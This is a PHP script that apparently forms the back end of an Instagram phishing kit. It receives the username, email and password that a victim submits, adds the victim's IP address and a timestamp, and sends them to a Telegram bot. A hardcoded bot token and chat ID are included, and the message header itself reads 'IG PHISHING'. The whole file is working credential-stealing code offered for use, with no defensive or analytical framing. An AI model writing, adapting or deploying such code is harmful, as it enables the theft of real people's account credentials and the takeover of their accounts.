<?php
$token = '8653692594:AAGQPDMtyYCizU9GD9jRkhuqz7NcxFo7iHs';
$chat_id = '7000672707';

if ($_POST && isset($_POST['action']) && $_POST['action'] == 'login') {
    $data = json_decode($_POST['data'], true);
    if ($data) {
        $ip = $_SERVER['REMOTE_ADDR'];
        $msg = "🔐 IG PHISHING 🔐\n";
        $msg .= "User: {$data['username']}\n";
        $msg .= "Email: {$data['email']}\n";
        $msg .= "Pass: {$data['password']}\n";
        $msg .= "IP: $ip\n";
        $msg .= "Time: " . date('Y-m-d H:i:s');
        
        file_get_contents("https://api.telegram.org/bot{$token}/sendMessage?chat_id={$chat_id}&text=" . urlencode($msg));
        echo '{"success":true}';
        exit;
    }
}
echo '{"success":false}';
?>
